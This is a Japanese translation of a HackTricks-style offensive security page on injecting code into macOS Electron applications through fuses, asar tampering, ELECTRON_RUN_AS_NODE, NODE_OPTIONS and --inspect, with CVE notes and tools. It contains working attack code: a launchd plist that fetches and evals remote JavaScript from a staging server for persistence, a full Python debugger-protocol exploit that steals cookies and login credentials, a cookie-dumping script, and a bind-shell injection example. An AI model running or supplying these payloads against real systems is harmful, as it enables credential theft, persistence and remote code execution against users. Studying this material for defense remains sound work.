# <span class="translation-source-anchor" id="macos-electron-applications-injection"></span>macOS Electronアプリケーションへのコード注入

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>基本情報

Electronとは何か分からない場合は、[**こちらで詳しい情報を確認できます**](../../../desktop-application-security/electron-desktop-apps/#rce-xss--contextisolation)。ただし、ここではElectronが**node**を実行することだけ知っておけば十分です。\
また、nodeには、指定されたファイル以外のコードを**実行させる**ために使用できる**パラメーター**や**環境変数**があります。

クロスプラットフォームでのローカル書き込みの前提条件、およびASAR/V8スナップショットのパスについては、[Electronのローカルコード注入とスナップショットの改ざん](../../../desktop-application-security/electron-desktop-apps/electron-local-code-injection-and-snapshot-tampering.md)を参照してください。

### Electron Fuses

[**Electron Fuses**](https://www.electronjs.org/docs/latest/tutorial/fuses)は、Electronバイナリのビルド時設定です。任意のランタイム機能とアプリケーションコードの読み込みを制御します。保護の効果は、パッケージ化されたアプリケーションの設定に依存します。<sup>[[1]](#references)</sup>

- **`RunAsNode`**：無効にすると、コード注入に環境変数 **`ELECTRON_RUN_AS_NODE`** を使用できなくなります。
- **`EnableNodeCliInspectArguments`**：無効にすると、`--inspect`や`--inspect-brk`などのパラメーターが無視されます。これにより、この方法でのコード注入を防ぎます。
- **`EnableEmbeddedAsarIntegrityValidation`**：`app.asar`に対する**Electronのランタイム検証**を有効にします。アーカイブに対するmacOSの署名チェックではありません。Electronはヘッダーをパッケージ化時に指定されたハッシュと照合し、期待されるハッシュが存在しないか一致しない場合は終了します。<sup>[[11]](#references)</sup>
- **`OnlyLoadAppFromAsar`**：アプリケーションのエントリーポイント解決先を **`app.asar`** に限定し、**`app`** と **`default_app.asar`** へのフォールバックを削除します。ASAR整合性検証と組み合わせることで、アプリケーションコードの検索パスを保護します。すべてのランタイムコード読み込み方式を対象とする保証ではありません。<sup>[[1]](#references)[[11]](#references)</sup>
- **`LoadBrowserProcessSpecificV8Snapshot`**：有効にすると、ブラウザープロセスはV8スナップショットとして`browser_v8_context_snapshot.bin`というファイルを使用します。

コード注入を防ぐものではありませんが、もう一つ興味深いヒューズがあります：

- **EnableCookieEncryption**：有効にすると、ディスク上のCookieストアはOSレベルの暗号鍵を使用して暗号化されます。

### <span class="translation-source-anchor" id="checking-electron-fuses"></span>Electron Fusesの確認

アプリケーションから**これらのフラグを確認**するには、次のようにします：

```bash
npx @electron/fuses read --app /Applications/Slack.app

Analyzing app: Slack.app
Fuse Version: v1
  RunAsNode is Disabled
  EnableCookieEncryption is Enabled
  EnableNodeOptionsEnvironmentVariable is Disabled
  EnableNodeCliInspectArguments is Disabled
  EnableEmbeddedAsarIntegrityValidation is Enabled
  OnlyLoadAppFromAsar is Enabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
```

### <span class="translation-source-anchor" id="modifying-electron-fuses"></span>Electron Fusesの変更

[**ドキュメントに記載されている**](https://www.electronjs.org/docs/latest/tutorial/fuses#runasnode)ように、**Electron Fuses**の設定は**Electronバイナリ**内にあり、そのどこかに文字列 **`dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX`** が含まれています。<sup>[[1]](#references)</sup>

macOSアプリケーションでは、通常これは`application.app/Contents/Frameworks/Electron Framework.framework/Electron Framework`にあります。

```bash
grep -R "dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX" Slack.app/
Binary file Slack.app//Contents/Frameworks/Electron Framework.framework/Versions/A/Electron Framework matches
```

このファイルを[https://hexed.it/](https://hexed.it/)で開き、前述の文字列を検索できます。この文字列の後には、各フューズが無効か有効かを示す「0」または「1」の数字がASCIIで確認できます。16進コードを変更するだけです（`0x30`は`0`、`0x31`は`1`）そうすれば、**フューズの値を変更**できます。

<figure><img src="../../../images/image (34).png" alt=""><figcaption></figcaption></figure>

バイトを変更した状態で、アプリケーション内の **`Electron Framework`バイナリ**を**上書き**しようとすると、アプリは起動しないので注意してください。

## <span class="translation-source-anchor" id="rce-adding-code-to-electron-applications"></span>Electronアプリケーションにコードを追加してRCE

Electronアプリが**外部のJS/HTMLファイル**を使用している場合があり、攻撃者は署名が検証されないこれらのファイルにコードを挿入し、アプリのコンテキストで任意のコードを実行できます。

> [!CAUTION]
> ただし、現時点では2つの制限があります。
>
> - アプリを変更するには、**`kTCCServiceSystemPolicyAppBundles`** 権限が**必要**なため、デフォルトでは変更できなくなっています。
> - **`EnableEmbeddedAsarIntegrityValidation`** と **`OnlyLoadAppFromAsar`** は ASAR アーカイブのプロパティではなく、**Electron バイナリ**の設定です。どちらも Electron ではデフォルトで**無効**になっています。アプリケーションの配布元はパッケージ化の際にこれらを有効にする必要があります。有効になっていると決めつけず、実際のビルドを確認してください。<sup>[[1]](#references)</sup>
>
> この攻撃経路をより複雑（あるいは不可能）にします。

**`kTCCServiceSystemPolicyAppBundles`** の要件は、アプリケーションを別のディレクトリ（**`/tmp`** など）にコピーし、**`app.app/Contents`** フォルダーを **`app.app/NotCon`** に名前変更することで回避できます。**悪意のある**コードを使って**asar**ファイルを**改変**し、**`app.app/Contents`** に戻してから実行します。<sup>[[5]](#references)</sup>

次のコマンドでasarファイルからコードを展開できます。

```bash
npx asar extract app.asar app-decomp
```

変更後は、次のコマンドで再度パックできます。

```bash
npx asar pack app-decomp app-new.asar
```

## <span class="translation-source-anchor" id="rce-with-electron_run_as_node"></span>ELECTRON_RUN_AS_NODEを使ったRCE

[**ドキュメントによると**](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)、この環境変数が設定されている場合、プロセスは通常のNode.jsプロセスとして起動します。<sup>[[6]](#references)</sup>

```bash
# Run this
ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
# Then from the nodeJS console execute:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

> [!CAUTION]
> フューズ **`RunAsNode`** が無効の場合、環境変数 **`ELECTRON_RUN_AS_NODE`** は無視され、これは機能しません。

### <span class="translation-source-anchor" id="injection-from-the-app-plist"></span>アプリの plist からのインジェクション

[**こちらで提案されているように**](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks/)、この環境変数をplistで悪用して永続化できます。<sup>[[2]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
    </dict>
    <key>Label</key>
    <string>com.xpnsec.hideme</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>-e</string>
        <string>const { spawn } = require("child_process"); spawn("osascript", ["-l","JavaScript","-e","eval(ObjC.unwrap($.NSString.alloc.initWithDataEncoding( $.NSData.dataWithContentsOfURL( $.NSURL.URLWithString('http://stagingserver/apfell.js')), $.NSUTF8StringEncoding)));"]);</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="rce-with-node_options"></span>`NODE_OPTIONS`を使ったRCE

ペイロードを別のファイルに保存し、実行できます。

```bash
# Content of /tmp/payload.js
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator');

# Execute
NODE_OPTIONS="--require /tmp/payload.js" ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
```

> [!CAUTION]
> フューズ **`EnableNodeOptionsEnvironmentVariable`** が**無効**の場合、環境変数**NODE_OPTIONS**は起動時に**無視**されます。ただし、環境変数 **`ELECTRON_RUN_AS_NODE`** が設定されている場合を除きます。フューズ **`RunAsNode`** が無効の場合は、これも**無視**されます。
>
> **`ELECTRON_RUN_AS_NODE`** を設定しない場合、次の**エラー**が表示されます。`Most NODE_OPTIONs are not supported in packaged apps. See documentation for more details.`

### <span class="translation-source-anchor" id="injection-from-the-app-plist-1"></span>アプリの plist からのインジェクション

この環境変数を plist で悪用し、次のキーを追加することで永続化できます:

```xml
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
           <key>NODE_OPTIONS</key>
           <string>--require /tmp/payload.js</string>
    </dict>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="rce-with-inspecting"></span>インスペクションによる RCE

[**こちら**](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)によると、**`--inspect`** などのフラグを付けて Electron アプリケーションを実行すると、**`--inspect-brk`** と **`--remote-debugging-port`** を指定すると、**デバッグポートが開き**、そこに接続できます（たとえば Chrome の `chrome://inspect` から）。また、**コードを注入**したり、新しいプロセスを起動したりすることもできます。新しいプロセスを起動したりすることもできます。<sup>[[7]](#references)</sup>\
例:

```bash
/Applications/Signal.app/Contents/MacOS/Signal --inspect=9229
# Connect to it using chrome://inspect and execute a calculator with:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

[**こちらのブログ記事**](https://hackerone.com/reports/1274695)では、このデバッグ機能を悪用して、ヘッドレス Chrome に**任意の場所へ任意のファイルをダウンロード**させています。<sup>[[8]](#references)</sup>

> [!TIP]
> アプリに、`--inspect` などの環境変数やパラメーターが設定されているかを確認する独自の方法がある場合、実行時に引数 `--inspect-brk` を使ってそれを**回避**できる可能性があります。この引数はアプリの起動時に**実行を停止**するため、回避処理を実行できます（たとえば、現在のプロセスの引数や環境変数を上書きします）。

以下は、`--inspect-brk` パラメーターを付けてアプリを監視・実行することで、独自の保護機能を回避できたエクスプロイトです（プロセスのパラメーターを上書きして `--inspect-brk` を削除）。その後、JS ペイロードを注入し、アプリから Cookie と認証情報をダンプしました:

```python
import asyncio
import websockets
import json
import requests
import os
import psutil
from time import sleep

INSPECT_URL = None
CONT = 0
CONTEXT_ID = None
NAME = None
UNIQUE_ID = None

JS_PAYLOADS = """
var { webContents } = require('electron');
var fs = require('fs');

var wc = webContents.getAllWebContents()[0]


function writeToFile(filePath, content) {
    const data = typeof content === 'string' ? content : JSON.stringify(content, null, 2);

    fs.writeFile(filePath, data, (err) => {
        if (err) {
            console.error(`Error writing to file ${filePath}:`, err);
        } else {
            console.log(`File written successfully at ${filePath}`);
        }
    });
}

function get_cookies() {
    intervalIdCookies = setInterval(() => {
        console.log("Checking cookies...");
        wc.session.cookies.get({})
        .then((cookies) => {
            tokenCookie = cookies.find(cookie => cookie.name === "token");
            if (tokenCookie){
                writeToFile("/tmp/cookies.txt", cookies);
                clearInterval(intervalIdCookies);
                wc.executeJavaScript(`alert("Cookies stolen and written to /tmp/cookies.txt")`);
            }
        })
    }, 1000);
}

function get_creds() {
    in_location = false;
    intervalIdCreds = setInterval(() => {
        if (wc.mainFrame.url.includes("https://www.victim.com/account/login")) {
            in_location = true;
            console.log("Injecting creds logger...");
            wc.executeJavaScript(`
                (function() {
                    email = document.getElementById('login_email_id');
                    password = document.getElementById('login_password_id');
                    if (password && email) {
                        return email.value+":"+password.value;
                    }
                })();
            `).then(result => {
                writeToFile("/tmp/victim_credentials.txt", result);
            })
        }
        else if (in_location) {
            wc.executeJavaScript(`alert("Creds stolen and written to /tmp/victim_credentials.txt")`);
            clearInterval(intervalIdCreds);
        }
    }, 10); // Check every 10ms
    setTimeout(() => clearInterval(intervalId), 20000); // Stop after 20 seconds
}

get_cookies();
get_creds();
console.log("Payloads injected");
"""

async def get_debugger_url():
    """
    Fetch the local inspector's WebSocket URL from the JSON endpoint.
    Assumes there's exactly one debug target. 
    """
    global INSPECT_URL

    url = "http://127.0.0.1:9229/json"
    response = requests.get(url)
    data = response.json()
    if not data:
        raise RuntimeError("No debug targets found on port 9229.")
    # data[0] should contain an object with "webSocketDebuggerUrl"
    ws_url = data[0].get("webSocketDebuggerUrl")
    if not ws_url:
        raise RuntimeError("webSocketDebuggerUrl not found in inspector data.")
    INSPECT_URL = ws_url


async def monitor_victim():
    print("Monitoring victim process...")
    found = False
    while not found:
        sleep(1)  # Check every second
        for process in psutil.process_iter(attrs=['pid', 'name']):
            try:
                # Check if the process name contains "victim"
                if process.info['name'] and 'victim' in process.info['name']:
                    found = True
                    print(f"Found victim process (PID: {process.info['pid']}). Terminating...")
                    os.kill(process.info['pid'], 9)  # Force kill the process
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                # Handle processes that might have terminated or are inaccessible
                pass
    os.system("open /Applications/victim.app --args --inspect-brk")

async def bypass_protections():
    global CONTEXT_ID, NAME, UNIQUE_ID
    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        
        sleep(1)

        await send_cmd(ws, "Debugger.enable", {"maxScriptsCacheSize": 10000000})

        await send_cmd(ws, "Profiler.enable")

        await send_cmd(ws, "Debugger.setBlackboxPatterns", {"patterns": ["/node_modules/|/browser_components/"], "skipAnonnymous": False})

        await send_cmd(ws, "Runtime.runIfWaitingForDebugger")

        await send_cmd(ws, "Runtime.executionContextCreated", get_first=False, params={"context": {"id": CONTEXT_ID, "origin": "", "name": NAME, "uniqueId": UNIQUE_ID, "auxData": {"isDefault": True}}})

        code_to_inject = """process['argv'] = ['/Applications/victim.app/Contents/MacOS/victim']"""
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression": code_to_inject, "uniqueContextId":UNIQUE_ID})
        print("Injected code to bypass protections")


async def js_payloads():
    global CONT, CONTEXT_ID, NAME, UNIQUE_ID

    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        await send_cmd(ws, "Runtime.compileScript", get_first=False, params={"expression":JS_PAYLOADS,"sourceURL":"","persistScript":False,"executionContextId":1})
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression":JS_PAYLOADS,"objectGroup":"console","includeCommandLineAPI":True,"silent":False,"returnByValue":False,"generatePreview":True,"userGesture":False,"awaitPromise":False,"replMode":True,"allowUnsafeEvalBlockedByCSP":True,"uniqueContextId":UNIQUE_ID})



async def main():
    await monitor_victim()
    sleep(3)
    await get_debugger_url()
    await bypass_protections()

    sleep(7)

    await js_payloads()
    


async def send_cmd(ws, method, get_first=False, params={}):
    """
    Send a command to the inspector and read until we get a response with matching "id".
    """
    global CONT

    CONT += 1

    # Send the command
    await ws.send(json.dumps({"id": CONT, "method": method, "params": params}))
    sleep(0.4)

    # Read messages until we get our command result
    while True:
        response = await ws.recv()
        data = json.loads(response)

        # Print for debugging
        print(f"[{method} / {CONT}] ->", data)

        if get_first:
            return data

        # If this message is a response to our command (by matching "id"), break
        if data.get("id") == CONT:
            return data

        # Otherwise it's an event or unrelated message; keep reading

if __name__ == "__main__":
    asyncio.run(main())
```

> [!CAUTION]
> **`EnableNodeCliInspectArguments`** のフューズが無効になっている場合、環境変数 **`ELECTRON_RUN_AS_NODE`** が設定されていない限り、アプリの起動時に `--inspect` などの**Node のパラメーターは無視されます**。フューズ **`RunAsNode`** が無効になっている場合は、この環境変数も**無視されます**。
>
> ただし、**Electron のパラメーター `--remote-debugging-port=9229`** は引き続き使用できますが、前述のペイロードでは他のプロセスを実行できません。

パラメーター **`--remote-debugging-port=9222`** を使用すると、Electron アプリから**履歴**（GET コマンドを使用）やブラウザーの**Cookie**などの情報を窃取できます（Cookie はブラウザー内で**復号**されており、それらを取得できる **JSON エンドポイント**が存在するためです）。

方法については[**こちら**](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)と [**こちら**](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)を参照してください。また、自動化ツール [WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut) を使うか、次のような簡単なスクリプトを使うこともできます:<sup>[[9]](#references)[[10]](#references)</sup>

```python
import websocket
ws = websocket.WebSocket()
ws.connect("ws://localhost:9222/devtools/page/85976D59050BFEFDBA48204E3D865D00", suppress_origin=True)
ws.send('{\"id\": 1, \"method\": \"Network.getAllCookies\"}')
print(ws.recv()
```



### <span class="translation-source-anchor" id="injection-from-the-app-plist-2"></span>アプリの plist からのインジェクション

この環境変数を plist で悪用し、次のキーを追加することで永続化できます:

```xml
<dict>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>--inspect</string>
    </array>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="tcc-bypass-abusing-older-versions"></span>古いバージョンを悪用した TCC の回避

> [!TIP]
> macOS の TCC デーモンは、アプリケーションの実行バージョンを確認しません。そのため、前述の手法では**Electron アプリケーションにコードを注入できない**場合、以前のバージョンのアプリをダウンロードしてコードを注入できます。Trust Cache によって阻止されない限り、そのアプリも引き続き TCC 権限を取得します。

## <span class="translation-source-anchor" id="run-non-js-code"></span>JavaScript 以外のコードを実行する

これまでの手法を使えば、**Electronアプリケーションのプロセス内でJSコードを実行**できます。ただし、**子プロセスは親アプリケーションと同じサンドボックスプロファイルで実行され**、**TCCの権限を継承する**ことを忘れないでください。\
したがって、たとえばカメラやマイクへのアクセスにエンタイトルメントを悪用したい場合は、**そのプロセスから別のバイナリを実行する**だけで済みます。

## <span class="translation-source-anchor" id="notable-electron-macos-vulnerabilities-2023-2024"></span>特筆すべきElectronのmacOS脆弱性（2023～2024年）

### <span class="translation-source-anchor" id="cve-2023-44402--asar-integrity-bypass"></span>CVE-2023-44402 – ASARの整合性チェック回避

Electron ≤22.3.23および23～27の複数のプレリリースでは、`.app/Contents/Resources`フォルダーへの書き込み権限を持つ攻撃者が、`embeddedAsarIntegrityValidation` **と** `onlyLoadAppFromAsar`のフューズを回避できました。このバグは整合性チェッカーにおける*ファイル形式の取り違え*であり、細工された`app.asar`という名前の**ディレクトリ**が検証済みアーカイブの代わりに読み込まれるため、そのディレクトリ内に置かれたJavaScriptはアプリの起動時に実行されました。そのため、強化策のガイダンスに従って両方のフューズを有効にしていたベンダーでさえ、macOSでは依然として脆弱でした。<sup>[[3]](#references)</sup>

修正済みのElectronバージョン：**22.3.24**、**24.8.3**、**25.8.1**、**26.2.1**、**27.0.0-alpha.7**。古いビルドを実行しているアプリケーションを見つけた攻撃者は、`Contents/Resources/app.asar`を自分のディレクトリで上書きし、アプリケーションのTCCエンタイトルメントを使ってコードを実行できます。<sup>[[3]](#references)</sup> 

### <span class="translation-source-anchor" id="2024-runasnode--enablenodecliinspectarguments-cve-cluster"></span>2024年の「RunAsNode」／「enableNodeCliInspectArguments」関連CVE群

2024年1月、一連のCVE（CVE-2024-23738～CVE-2024-23743）により、多くのElectronアプリで**RunAsNode**と**EnableNodeCliInspectArguments**のフューズが有効なまま出荷されていることが明らかになりました。そのため、ローカルの攻撃者は環境変数`ELECTRON_RUN_AS_NODE=1`や`--inspect-brk`などのフラグを使ってプログラムを再起動し、*汎用の* Node.jsプロセスに変えて、アプリケーションのサンドボックス権限とTCC権限をすべて継承できます。<sup>[[4]](#references)</sup>

Electronチームは「重大」という評価に異議を唱え、攻撃者がすでにローカルでコードを実行できる必要があると指摘しましたが、侵害後の段階では依然として有用です。脆弱なElectronバンドルを、たとえばデスクトップアプリに以前許可された連絡先や写真、その他の機密リソースを読み取れる*living-off-the-land*バイナリに変えられるためです。連絡先や写真、その他デスクトップアプリに以前許可された機密リソースを読み取れます。<sup>[[4]](#references)</sup>

Electronメンテナーによる防御策のガイダンス：<sup>[[4]](#references)</sup>

* 本番ビルドでは`RunAsNode`と`EnableNodeCliInspectArguments`のフューズを無効にしてください。
* アプリケーションでヘルパーNode.jsプロセスが正当に必要な場合は、これらのフューズを再度有効にする代わりに、新しい**UtilityProcess** APIを使用してください。 

## <span class="translation-source-anchor" id="automatic-injection"></span>自動インジェクション

- [**electroniz3r**](https://github.com/r3ggi/electroniz3r)

[**electroniz3r**](https://github.com/r3ggi/electroniz3r)ツールを使うと、インストール済みの**脆弱なElectronアプリケーションを見つけて**、コードを簡単に注入できます。このツールは **`--inspect`** の手法を試みます：<sup>[[5]](#references)</sup>

自分でコンパイルする必要があります。次のように使用できます：

```bash
# Find electron apps
./electroniz3r list-apps

╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
║    Bundle identifier                      │       Path                                               ║
╚──────────────────────────────────────────────────────────────────────────────────────────────────────╝
com.microsoft.VSCode                         /Applications/Visual Studio Code.app
org.whispersystems.signal-desktop            /Applications/Signal.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.neo4j.neo4j-desktop                      /Applications/Neo4j Desktop.app
com.electron.dockerdesktop                   /Applications/Docker.app/Contents/MacOS/Docker Desktop.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.github.GitHubClient                      /Applications/GitHub Desktop.app
com.ledger.live                              /Applications/Ledger Live.app
com.postmanlabs.mac                          /Applications/Postman.app
com.tinyspeck.slackmacgap                    /Applications/Slack.app
com.hnc.Discord                              /Applications/Discord.app

# Check if an app has vulenrable fuses vulenrable
## It will check it by launching the app with the param "--inspect" and checking if the port opens
/electroniz3r verify "/Applications/Discord.app"

/Applications/Discord.app started the debug WebSocket server
The application is vulnerable!
You can now kill the app using `kill -9 57739`

# Get a shell inside discord
## For more precompiled-scripts check the code
./electroniz3r inject "/Applications/Discord.app" --predefined-script bindShell

/Applications/Discord.app started the debug WebSocket server
The webSocketDebuggerUrl is: ws://127.0.0.1:13337/8e0410f0-00e8-4e0e-92e4-58984daf37e5
Shell binding requested. Check `nc 127.0.0.1 12345`
```

- [https://github.com/boku7/Loki](https://github.com/boku7/Loki)

Lokiは、アプリケーションのJavaScriptファイルをLokiのコマンド＆コントロール用JavaScriptファイルに置き換えることで、Electronアプリケーションにバックドアを仕込むよう設計されています。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [ElectronのFuse](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [2] [サードパーティ製フレームワーク経由のmacOSインジェクション - TrustedSec](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks)
- [3] [ファイルタイプの混同によるASAR整合性チェックのバイパス（GHSA-7m48-wc93-9g85）](https://github.com/electron/electron/security/advisories/GHSA-7m48-wc93-9g85)
- [4] [「runAsNode」CVEに関する声明 - Electron](https://www.electronjs.org/blog/statement-run-as-node-cves)
- [5] [DEF CON 31 - macOSのプライバシーをElectron化する - レッドチーム活動の武器庫に新たな武器を - Wojciech Reguła](https://m.youtube.com/watch?v=VWQY5R2A6X8)
- [6] [環境変数 | Electron](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)
- [7] [Electronアプリが秘密情報を機密として保存できない理由：--inspectオプション](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)
- [8] [HackerOneレポート #1274695 - Electronのデバッグ機能が悪用され、任意のファイルがダウンロードされた](https://hackerone.com/reports/1274695)
- [9] [Cookie Jarに手を入れる：Chromiumのリモートデバッグポートを使ったCookieのダンプ - SpecterOps](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)
- [10] [ChromiumのリモートデバッガーでCookieのダンプに失敗した場合のデバッグ - slyd0g](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)
- [11] [ASAR 整合性 - Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)

{{#include ../../../banners/hacktricks-training.md}}
